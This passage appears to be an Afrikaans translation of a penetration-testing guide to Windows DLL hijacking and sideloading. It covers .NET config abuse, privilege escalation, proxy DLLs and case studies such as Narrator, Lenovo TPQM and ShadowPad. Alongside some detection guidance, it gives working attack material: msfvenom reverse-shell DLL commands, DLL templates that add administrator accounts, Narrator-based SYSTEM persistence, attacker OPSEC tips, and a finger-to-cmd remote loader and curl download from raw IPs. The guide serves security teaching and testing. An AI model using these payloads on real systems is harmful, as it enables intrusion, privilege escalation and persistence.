Daar is waargeneem dat hierdie tegniek in die praktyk gebruik word om veelstadium-sywaartse laaikettings aan te dryf: ’n aanvanklike lanseerder laat ’n helper-DLL neer, wat dan ’n Microsoft-ondertekende, kapbare binêre lêer met ’n pasgemaakte DllPath begin om te dwing dat die aanvaller se DLL uit ’n stellingsgids gelaai word.<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>.NET AppDomainManager-kaping deur middel van `.exe.config`

Vir **.NET Framework**-teikens kan sywaartse laai **voor `Main()`** plaasvind sonder om geheue te wysig, deur die toepassing se aangrensende **`.exe.config`**-lêer te misbruik. In plaas daarvan om net op die Win32-DLL-soekvolgorde staat te maak, plaas die aanvaller ’n wettige .NET EXE langs ’n kwaadwillige konfigurasielêer en een of meer samestellings wat deur die aanvaller beheer word.

Hoe die ketting werk:<sup>[[15]](#references)[[22]](#references)</sup>
1. Die gasheer-EXE begin en die **CLR lees `<exe>.config`**.
2. Die konfigurasie stel **`<appDomainManagerAssembly>`** en **`<appDomainManagerType>`** in sodat die looptyd ’n `AppDomainManager` skep wat deur die aanvaller beheer word.
3. Die kwaadwillige bestuurder verkry **uitvoering voor `Main()`** binne die vertroude gasheerproses.
4. Dieselfde konfigurasie kan die CLR dwing om eers plaaslike samestellings op te los (byvoorbeeld `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`) en kan looptydvalidering/telemetrie verswak sonder om inline regstellings te maak.

Patroon in die styl van ’n veldtog (presiese nesvorming kan wissel na gelang van die direktief / CLR-weergawe):

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

Waarom dit nuttig is:
- **`<probing privatePath="."/>`** hou assembly-resolusie in die toepassingsgids, wat die vouer in ’n voorspelbare sideloading-oppervlak verander.<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** verskuif uitvoering na aanvallerkode tydens CLR-inisialisering, voordat die wettige toepassing se logika loop.<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** kan ’n full-trust-toepassing toelaat om ongetekende of gepeuterde assemblies te laai sonder dat sterknaamvalidering misluk.<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`** vermy herleidings deur uitgewerbeleide na nuwer assemblies.<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** maak looptydkeuse meer voorspelbaar.<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** is besonder interessant, omdat die **CLR sy eie ETW-sigbaarheid uit die konfigurasie deaktiveer**, eerder as dat die implantaat `EtwEventWrite` in die geheue regmaak.

Operasionele patroon wat in onlangse veldtogte waargeneem is:
- Fase 1 plaas `setup.exe`, `setup.exe.config` en plaaslike assemblies.
- Fase 2 kopieer dit na ’n geloofwaardige **AppData-opdateringsgids**, hernoem die gasheer na iets soos `update.exe` en herbegin dit via ’n **geskeduleerde taak**.
- Fase 3 verifieer die uitvoeringskonteks (byvoorbeeld die verwagte ouerproses `svchost.exe` vanaf Task Scheduler) voordat die finale RAT-DLL/uitvoerfunksie gelaai word.

Idees vir opsporing:
- Ondertekende of andersins wettige **.NET-uitvoerbare lêers** wat met verdagte aangrensende **`.config`**-lêers in skryfbare gebruikerliggings loop.
- `.config`-lêers wat **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`** of **`etwEnable enabled="false"`** bevat.
- Geskeduleerde take wat hernoemde opdateringsbinaries vanaf **`%LOCALAPPDATA%`**- of toepassing-spesifieke `\bin\update\`-gidse herbegin.
- Ouer-/kind-proseskettings waarin ’n geskeduleerde taak ’n vertroude .NET-gasheer begin wat onmiddellik nie-verskaffer-assemblies uit sy eie gids laai.

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Uitsonderings op DLL-soekvolgorde in Windows-dokumentasie

Sekere uitsonderings op die standaard DLL-soekvolgorde word in Windows-dokumentasie vermeld:

- Wanneer ’n **DLL met dieselfde naam as een wat reeds in die geheue gelaai is** teëgekom word, omseil die stelsel die gewone soektog. In plaas daarvan kontroleer dit vir herleiding en ’n manifest voordat dit na die DLL wat reeds in die geheue is, terugval. **In hierdie scenario soek die stelsel nie na die DLL nie**.
- In gevalle waar die DLL vir die huidige Windows-weergawe as ’n **bekende DLL** herken word, gebruik die stelsel sy weergawe van die bekende DLL, saam met enige afhanklike DLL’s daarvan, **en laat dit die soekproses agterweë**. Die registersleutel **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** bevat ’n lys van hierdie bekende DLL’s.
- Indien ’n **DLL afhanklikhede het**, word daar na hierdie afhanklike DLL’s gesoek asof hulle slegs deur hul **modulename** aangedui is, ongeag of die aanvanklike DLL deur ’n volledige pad geïdentifiseer is.

### <span class="translation-source-anchor" id="escalating-privileges"></span>Voorregte-eskalasie

**Vereistes**:

- Identifiseer ’n proses wat onder **ander voorregte** werk of sal werk (horisontale of laterale beweging), en wat **’n DLL ontbreek**.
- Maak seker dat **skryftoegang** beskikbaar is vir enige **gids** waarin daar na die **DLL** **gesoek sal word**. Hierdie ligging kan die gids van die uitvoerbare lêer of ’n gids binne die stelselpad wees.

Hierdie voorvereistes kom nie gewoonlik by verstek voor nie: bevoorregte uitvoerbare lêers het gewoonlik nie ontbrekende DLL-afhanklikhede nie, en standaardgebruikers kan gewoonlik nie na stelselsoekpadgidse skryf nie. Swak gekonfigureerde omgewings kan steeds albei toestande blootlê.\
As daar aan die vereistes voldoen word, kyk na die [UACME](https://github.com/hfiref0x/UACME)-projek. Hoewel die hoofdoel daarvan is om UAC te omseil, bevat dit DLL-hijacking-PoC’s vir spesifieke Windows-weergawes wat dikwels aangepas kan word vir die skryfbare gids wat jy gevind het.

Let daarop dat jy **jou toestemmings in ’n vouer kan nagaan** deur die volgende te doen:<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

En **kontroleer die toestemmings van alle vouers binne PATH**:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Jy kan ook die imports van ’n uitvoerbare lêer en die exports van ’n dll nagaan met:

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

Vir ’n volledige gids oor hoe om **DLL-kaping te misbruik om voorregte te eskaleer** met toestemming om na ’n **System Path-lêergids** te skryf, kyk na:


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>Outomatiese nutsmiddels

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)sal nagaan of jy skryftoestemmings het vir enige lêergids binne die stelsel-PAD.\
Ander interessante outomatiese nutsmiddels om hierdie kwesbaarheid te ontdek, is **PowerSploit-funksies**: _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ en _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>Voorbeeld

As jy ’n uitbuitbare scenario vind, is een van die belangrikste dinge om dit suksesvol uit te buit om ’n dll te **skep wat ten minste al die funksies uitvoer wat die uitvoerbare lêer daaruit sal invoer**. Let nietemin daarop dat DLL-kaping handig te pas kom om [van Medium Integrity-vlak na High te **eskaleer (deur UAC te omseil)**](../../authentication-credentials-uac-and-efs/index.html#uac) of van[ **High Integrity na SYSTEM**](../index.html#from-high-integrity-to-system)**.** Jy kan ’n voorbeeld vind van **hoe om ’n geldige dll te skep** in hierdie DLL-kapingstudie wat op DLL-kaping vir uitvoering fokus: [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows)**.**\
Boonop kan jy in die **volgende afdelin**g ’n paar **basiese dll-kodes** vind wat nuttig kan wees as **sjablone** of om ’n **dll met nie-verpligte uitgevoerde funksies** te skep.

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**Skep en stel DLL’s saam**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**DLL-proksifisering**

Basies is ’n **DLL-instaanbediener** ’n DLL wat jou **kwaadwillige kode kan uitvoer wanneer dit gelaai word**, maar ook kan **blootlê** en **werk** soos **verwag** deur alle oproepe na die werklike biblioteek **aan te stuur**.

Met die nutsmiddel [**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) of [**Spartacus**](https://github.com/Accenture/Spartacus) kan jy eintlik **’n uitvoerbare lêer aandui en die biblioteek kies** wat jy wil proksifiseer, en ’n **geproksifiseerde dll genereer**, of die **DLL aandui** en ’n **geproksifiseerde dll genereer**.

### **Meterpreter**

**Kry ’n rev shell (x64):**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Kry 'n meterpreter (x86):**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Skep ’n gebruiker (x86, ek het nie ’n x64-weergawe gesien nie):**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>Jou eie

In baie gevalle moet die DLL wat jy saamstel **elke funksie uitvoer wat deur die slagofferproses ingevoer word**. As ’n vereiste uitvoer ontbreek, kan die binêre lêer dit nie oplos nie en misluk die uitbuiting.

<details>
<summary>C-DLL-sjabloon (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>C++ DLL-voorbeeld met gebruikerskepping</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>Alternatiewe C-DLL met draadinskrywing</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>NativeAOT-DLL met uitvoer-geaktiveerde initialisering

’n selfstandige **.NET NativeAOT-gedeelde biblioteek** kan as die geplante native DLL gebruik word sonder om ’n eksplisiete `DllMain` te implementeer. Voer statiese C#-metodes uit met `[UnmanagedCallersOnly(EntryPoint = "...")]`; wanneer die native gasheer een van hierdie samesteller-gegenereerde toegangspunte aanroep, inisialiseer NativeAOT die module en loop ’n `[ModuleInitializer]`-metode voordat die uitgevoerde C#-liggaam loop. Die uitvoer vereis nie dat ’n afsonderlik geïnstalleerde .NET-looptyd geïnstalleer is nie.<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

Die DLL benodig steeds die **uitvoername en ABI-versoenbare handtekeninge** wat die gekose gasheer werklik aanroep. Minimale stompe kan genoeg wees om initialisering te aktiveer, maar ontbrekende uitvoere kan laai verhoed, en ’n verkeerde handtekening kan die oproep beskadig. Lys die gasheer se invoere op en bevestig die resultaat met `dumpbin /exports payload.dll` voordat die uitvoer hernoem word na die afhanklikheidsnaam wat die gasheer verwag.<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>Minimale NativeAOT-uitgevoerde DLL</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

Stel die projek op as 'n selfstandige Windows-inheemse gedeelde biblioteek:<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

Plaas die hernoemde DLL langs die gekopieerde, kwesbare uitvoerbare lêer en begin die gasheer via die kodepad wat die versoenbare uitvoerbare funksie aanroep. Hierdie initialiseringsbenadering vermy dat komplekse werk direk in `DllMain` geplaas word, maar die voorwaardes vir sideloading bly onveranderd: die laaier moet die afhanklikheid volgens naam oplos, die toepassingsgids kies en dit nie eers via KnownDLLs, ’n reeds gelaaide module, SxS-herleiding of beperkte `LOAD_LIBRARY_SEARCH_*`-vlae voorsien nie.<sup>[[26]](#references)[[30]](#references)</sup>

Sien [Windows C-lootsvragte](../windows-c-payloads.md) vir konvensionele inheemse sjablone. ’n Sideloaded eerste fase kan daarna [prosesuitholling](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe) uitvoer, maar dit is ’n afsonderlike inspuitingstegniek en nie deel van DLL-resolusie nie.

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>Opsporing: DLL-nabootsing-biblioteekladings

Elastic Defend 9.5.0 verryk ’n biblioteeklaaigebeurtenis met `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"` wanneer die gelaaide lêer nie deur Microsoft onderteken is nie en sy lêernaam ooreenstem met ’n naam in Elastic se gekaste inventaris van Windows-/stelsel-DLL’s. Dit verskuif lêernaaminventaris, ontleding van stelselliggings en handtekeninge na die eindpuntsensor; die kern-EQL kan dus vereenvoudig word tot:<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

Beskou die verryking as ’n waardevolle pivot eerder as bewys op sigself. Verhoog die vertroue wanneer ’n ondertekende gasheer die DLL uit sy eie **gebruiker-skryfbare** gids laai, die DLL ongeteken/onbetroubaar is, en `dll.Ext.relative_file_creation_time` aandui dat dit kort voor laai geskep is. Beperk uitsluitings tot die presiese uitgewer + gasheerproses + installasiepad; moenie ’n botsende DLL-naam wêreldwyd onderdruk nie, want wettige installeerders en toepassings kan private biblioteke met stelselagtige name insluit.<sup>[[26]](#references)</sup>

Op sensors sonder daardie verryking, benader die gedrag deur ’n botsende DLL-naam met ’n nie-stelsel-laaipad, ’n ontbrekende/ongeldige Microsoft-handtekening en ’n kort lêerskepping-tot-laai-interval te korreleer. Dit vereis ’n bygehoue DLL-naam-inventaris en noukeurige uitsluitings vir `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS` en ander goedgekeurde ontplooiingspaaie.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>Gevallestudie: Narrator OneCore TTS-lokalisering-DLL-kaping (Toeganklikheid/AT's)

Windows Narrator.exe ondersoek steeds tydens aanvang ’n voorspelbare, taalspesifieke lokalisering-DLL wat gekaap kan word vir arbitrêre kode-uitvoering en volharding.<sup>[[7]](#references)</sup>

Sleutelfeite
- Ondersoekpad (huidige bouweergawes): `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US).
- Verouderde pad (ouer bouweergawes): `%windir%\System32\speech\engine\tts\msttslocenus.dll`.
- As ’n skryfbare, deur ’n aanvaller beheerde DLL by die OneCore-pad bestaan, word dit gelaai en `DllMain(DLL_PROCESS_ATTACH)` word uitgevoer. Geen exports word vereis nie.

Ontdekking met Procmon
- Filter: `Process Name is Narrator.exe` en `Operation is Load Image` of `CreateFile`.
- Begin Narrator en let op die poging om die bogenoemde pad te laai.

Minimale DLL
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

OPSEC-stilte
- ’n Naïewe hijack sal die UI laat praat/uitlig. Om stil te bly, lys Narrator-drade wanneer dit aangeheg word, maak die hoofdraad oop (`OpenThread(THREAD_SUSPEND_RESUME)`) en laat loop `SuspendThread` daarop; gaan voort in jou eie draad. Sien PoC vir die volledige kode.<sup>[[8]](#references)</sup>

Sneller en volharding via Accessibility-konfigurasie
- Gebruikerskonteks (HKCU): `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SYSTEM (HKLM): `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Met bogenoemde laai die aanvang van Narrator die geplante DLL. Druk op die veilige werkskerm (aanmeldskerm) CTRL+WIN+ENTER om Narrator te begin; jou DLL word as SYSTEM op die veilige werkskerm uitgevoer.

RDP-geaktiveerde SYSTEM-uitvoering (laterale beweging)
- Laat die klassieke RDP-sekuriteitslaag toe: `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- Gebruik RDP om aan die gasheer te koppel en druk CTRL+WIN+ENTER op die aanmeldskerm om Narrator te begin; jou DLL word as SYSTEM op die veilige werkskerm uitgevoer.
- Uitvoering stop wanneer die RDP-sessie sluit—spuit dit in/migreer dit dadelik.

Bring Your Own Accessibility (BYOA)
- Jy kan ’n ingeboude Accessibility Tool (AT)-registerinskrywing kloon (bv. CursorIndicator), dit wysig sodat dit na ’n willekeurige binêre lêer/DLL wys, dit invoer en dan `configuration` op die naam van daardie AT stel. Dit tree as ’n instaanbediener op vir willekeurige uitvoering onder die Accessibility-raamwerk.

Notas
- Om onder `%windir%\System32` te skryf en HKLM-waardes te verander, vereis administrateurregte.
- Alle loonvraglogika kan in `DLL_PROCESS_ATTACH` wees; geen uitvoere word benodig nie.

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>Gevallestudie: CVE-2025-1729 - Privilege Escalation Using TPQMAssistant.exe

Hierdie geval demonstreer **Phantom DLL Hijacking** in Lenovo se TrackPoint Quick Menu (`TPQMAssistant.exe`), wat as **CVE-2025-1729** opgespoor word.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>Besonderhede van die kwesbaarheid

- **Komponent**: `TPQMAssistant.exe` geleë by `C:\ProgramData\Lenovo\TPQM\Assistant\`.
- **Geskeduleerde taak**: `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` loop daagliks om 9:30 vm. in die konteks van die aangemelde gebruiker.
- **Gidstoestemmings**: Skryfbaar deur `CREATOR OWNER`, wat plaaslike gebruikers toelaat om willekeurige lêers daarin te plaas.
- **DLL-soekgedrag**: Probeer eers `hostfxr.dll` vanuit sy werksgids laai en teken "NAME NOT FOUND" aan indien dit ontbreek, wat aandui dat die plaaslike gids soekvoorrang geniet.

### <span class="translation-source-anchor" id="exploit-implementation"></span>Uitbuitingsimplementering

’n Aanvaller kan ’n kwaadwillige `hostfxr.dll`-stub in dieselfde gids plaas en die ontbrekende DLL uitbuit om kode-uitvoering in die gebruiker se konteks te bewerkstellig:

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>Aanvalsvloei

1. Plaas as ’n standaardgebruiker `hostfxr.dll` in `C:\ProgramData\Lenovo\TPQM\Assistant\`.
2. Wag totdat die geskeduleerde taak om 9:30 vm. in die konteks van die huidige gebruiker loop.
3. As ’n administrateur aangemeld is wanneer die taak loop, word die kwaadwillige DLL in die administrateur se sessie met medium integriteit uitgevoer.
4. Kombineer standaardtegnieke om UAC te omseil om van medium integriteit na SYSTEM-voorregte te verhoog.

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>Gevallestudie: MSI CustomAction-dropper + DLL-sylaai via ’n ondertekende gasheer (wsc_proxy.exe)

Bedreigingsakteurs kombineer dikwels MSI-gebaseerde droppers met DLL-sylaai om loonvragte onder ’n vertroude, ondertekende proses uit te voer.<sup>[[10]](#references)</sup>

Kettingoorsig
- Die gebruiker laai ’n MSI af. ’n CustomAction loop stilweg tydens die GUI-installasie (bv. LaunchApplication of ’n VBScript-aksie) en rekonstrueer die volgende stadium uit ingebedde hulpbronne.
- Die dropper skryf ’n wettige, ondertekende EXE en ’n kwaadwillige DLL na dieselfde gids (voorbeeldpaar: Avast-ondertekende wsc_proxy.exe + aanvallerbeheerde wsc.dll).
- Wanneer die ondertekende EXE begin word, laai die Windows-DLL-soekvolgorde eers wsc.dll uit die werkgids en voer aanvallerskode onder ’n ondertekende ouerproses uit (ATT&CK T1574.001).

MSI-ontleding (waarna om te soek)
- CustomAction-tabel:
  - Soek inskrywings wat uitvoerbare lêers of VBScript laat loop. Voorbeeld van ’n verdagte patroon: LaunchApplication voer ’n ingebedde lêer in die agtergrond uit.
  - Inspekteer in Orca (Microsoft Orca.exe) die CustomAction-, InstallExecuteSequence- en Binary-tabelle.
- Ingebedde/verdeelde loonvragte in die MSI-CAB:
  - Administratiewe onttrekking: msiexec /a package.msi /qb TARGETDIR=C:\out
  - Of gebruik lessmsi: lessmsi x package.msi C:\out
  - Soek verskeie klein fragmente wat deur ’n VBScript-CustomAction aanmekaargevoeg en gedekripteer word. Algemene vloei:

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

Praktiese sideloading met wsc_proxy.exe
- Plaas hierdie twee lêers in dieselfde vouer:
  - wsc_proxy.exe: wettige, ondertekende gasheer (Avast). Die proses probeer om wsc.dll volgens naam uit sy gids te laai.
  - wsc.dll: DLL van die aanvaller. As geen spesifieke uitvoere vereis word nie, kan DllMain voldoende wees; andersins, bou ’n proxy-DLL en herlei die vereiste uitvoere na die egte biblioteek terwyl die payload in DllMain uitgevoer word.
- Bou ’n minimale DLL-payload:

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- Vir uitvoervereistes, gebruik ’n proxy-raamwerk (bv. DLLirant/Spartacus) om ’n forwarding-DLL te genereer wat ook jou payload uitvoer.

- Hierdie tegniek maak staat op DLL-naamresolusie deur die gasheerbinêr. As die gasheer absolute paaie of veilige-laaivlae (bv. LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories) gebruik, kan die kaping misluk.
- KnownDLLs, SxS en forwarded exports kan die prioriteitsvolgorde beïnvloed en moet in ag geneem word wanneer die gasheerbinêr en export-stel gekies word.

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>Ondertekende triades + geënkripteerde payloads (ShadowPad-gevallestudie)

Check Point het beskryf hoe Ink Dragon ShadowPad ontplooi met behulp van ’n **drie-lêer-triade** om in te meng by wettige sagteware terwyl die kernpayload geënkripteer op skyf gehou word:<sup>[[12]](#references)</sup>

1. **Ondertekende gasheer-EXE** – verskaffers soos AMD, Realtek of NVIDIA word misbruik (`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`). Die aanvallers hernoem die uitvoerbare lêer sodat dit soos ’n Windows-binêr lyk (byvoorbeeld `conhost.exe`), maar die Authenticode-handtekening bly geldig.
2. **Kwaadwillige laai-DLL** – word langs die EXE geplaas met ’n verwagte naam (`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`). Die DLL is gewoonlik ’n MFC-binêr wat met die ScatterBrain-raamwerk verdoesel is; sy enigste taak is om die geënkripteerde blob op te spoor, dit te dekripteer en ShadowPad reflektief te karteer.
3. **Geënkripteerde payload-blob** – word dikwels as `<name>.tmp` in dieselfde gids gestoor. Nadat die gedekripteerde payload in die geheue gekarteer is, verwyder die laaier die TMP-lêer om forensiese bewyse te vernietig.

Notas oor tradecraft:

* Deur die ondertekende EXE te hernoem (terwyl die oorspronklike `OriginalFileName` in die PE-kopskrif behou word), kan dit hom as ’n Windows-binêr voordoen en terselfdertyd die verskafferhandtekening behou; boots dus Ink Dragon se gewoonte na om `conhost.exe`-agtige binêre lêers te plaas wat in werklikheid AMD/NVIDIA-hulpprogramme is.
* Omdat die uitvoerbare lêer vertrou bly, hoef die meeste allowlisting-kontroles net toe te laat dat jou kwaadwillige DLL langsaan geplaas word. Fokus daarop om die laai-DLL aan te pas; die ondertekende ouerproses kan gewoonlik onveranderd loop.
* ShadowPad se dekripteerder verwag dat die TMP-blob langs die laaier is en skryfbaar is sodat dit die lêer kan nulstel nadat dit gekarteer is. Hou die gids skryfbaar totdat die payload gelaai is; sodra dit in die geheue is, kan die TMP-lêer veilig vir OPSEC verwyder word.

### <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>LOLBAS-stager + ketting vir die sylaai van ’n gefaseerde argief (finger → tar/curl → WMI)

Operateurs kombineer DLL-sylaai met LOLBAS sodat die enigste pasgemaakte artefak op skyf die kwaadwillige DLL langs die vertroude EXE is:<sup>[[1]](#references)</sup>

- **Afgeleë bevel-laaier (Finger):** Verborge PowerShell begin `cmd.exe /c`, haal bevele by ’n Finger-bediener op en stuur dit via ’n pipe na `cmd`:

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host` haal teks oor TCP/79 op; `| cmd` voer die bedienerrespons uit, sodat operateurs die tweede stadium aan die bedienerkant kan roteer.

- **Ingeboude aflaai/uitpak:** Laai ’n argief met ’n onskadelike uitbreiding af, pak dit uit en plaas die sideload-teiken plus DLL in ’n ewekansige `%LocalAppData%`-vouer:

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` versteek vordering en volg herleidings; `tar -xf` gebruik Windows se ingeboude tar.

- **WMI/CIM-bekendstelling:** Begin die EXE via WMI sodat telemetrie ’n CIM-geskepte proses wys terwyl dit die saamgeplaaste DLL laai:

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - Werk met binaries wat plaaslike DLL's verkies (bv. `intelbq.exe`, `nearby_share.exe`); die loonvrag (bv. Remcos) loop onder die vertroude naam.

- **Opsporing:** Stel 'n waarskuwing in vir `forfiles` wanneer `/p`, `/m` en `/c` saam voorkom; dit is ongewoon buite admin-skripte.


